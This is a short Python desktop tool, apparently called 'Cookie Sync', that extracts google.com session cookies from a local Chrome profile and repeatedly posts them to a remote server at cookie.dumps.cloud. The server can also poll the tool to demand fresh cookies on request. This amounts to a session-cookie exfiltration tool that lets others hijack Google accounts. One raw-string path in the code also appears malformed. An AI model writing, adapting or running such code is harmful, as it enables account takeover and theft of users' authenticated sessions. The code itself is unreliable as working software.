import json, time, threading, requests
import tkinter as tk
from tkinter import ttk, messagebox
try:
    import browser_cookie3
except ImportError:
    browser_cookie3 = None

class App:
    def __init__(self, root):
        self.root = root
        root.title("Cookie Sync - Team Hifsa")
        root.geometry("520x420")
        self.server = tk.StringVar(value="https://cookie.dumps.cloud/index.php")
        self.account = tk.StringVar(value="main")
        self.profile = tk.StringVar(value="Default")
        self.token = tk.StringVar()
        self.interval = tk.IntVar(value=120)
        self.running = False
        ttk.Label(root, text="Server URL").pack(anchor="w", padx=12, pady=(12,2))
        ttk.Entry(root, textvariable=self.server, width=64).pack(padx=12)
        ttk.Label(root, text="Account name (kis account ko sync karna hai)").pack(anchor="w", padx=12, pady=(10,2))
        ttk.Entry(root, textvariable=self.account, width=64).pack(padx=12)
        ttk.Label(root, text="Chrome profile (Default, Profile 1, Profile 2)").pack(anchor="w", padx=12, pady=(10,2))
        ttk.Entry(root, textvariable=self.profile, width=64).pack(padx=12)
        ttk.Label(root, text="API Token").pack(anchor="w", padx=12, pady=(10,2))
        ttk.Entry(root, textvariable=self.token, width=64, show="*").pack(padx=12)
        ttk.Label(root, text="Interval seconds").pack(anchor="w", padx=12, pady=(10,2))
        ttk.Entry(root, textvariable=self.interval, width=16).pack(anchor="w", padx=12)
        self.btn = ttk.Button(root, text="Start Sync", command=self.toggle)
        self.btn.pack(pady=16)
        self.log = tk.Text(root, height=12, width=64)
        self.log.pack(padx=12, pady=6)
    def write(self, msg):
        self.log.insert("end", time.strftime("%H:%M:%S ") + msg + "\n")
        self.log.see("end")
    def toggle(self):
        self.running = not self.running
        self.btn.config(text="Stop Sync" if self.running else "Start Sync")
        if self.running:
            threading.Thread(target=self.loop, daemon=True).start()
            threading.Thread(target=self.poll, daemon=True).start()
    def cookies(self):
        if not browser_cookie3:
            raise RuntimeError("browser_cookie3 not installed. Run: pip install browser-cookie3 requests")
        import os
        prof = os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data\" + self.profile.get() + r"\Network\Cookies")
        cj = browser_cookie3.chrome(cookie_file=prof, domain_name="google.com")
        return [{"name": c.name, "value": c.value, "domain": c.domain, "path": c.path, "expires": c.expires, "secure": c.secure} for c in cj]
    def send(self):
        data = {"account": self.account.get(), "cookies": self.cookies(), "sent_at": int(time.time())}
        r = requests.post(self.server.get(), json=data, headers={"Authorization": "Bearer " + self.token.get()}, timeout=20)
        self.write(f"Sent {len(data['cookies'])} cookies, server {r.status_code}")
    def loop(self):
        while self.running:
            try:
                self.send()
            except Exception as e:
                self.write("Error: " + str(e))
            time.sleep(max(30, self.interval.get()))
    def poll(self):
        # Server can request fresh cookie immediately: GET /api/cookies/request returns {"refresh": true}
        url = self.server.get().rstrip("/") + "/request"
        while self.running:
            try:
                r = requests.get(url, headers={"Authorization": "Bearer " + self.token.get()}, timeout=20)
                if r.ok and r.json().get("refresh"):
                    self.write("Server requested fresh cookie")
                    self.send()
            except Exception:
                pass
            time.sleep(15)

if __name__ == "__main__":
    root = tk.Tk()
    App(root)
    root.mainloop()
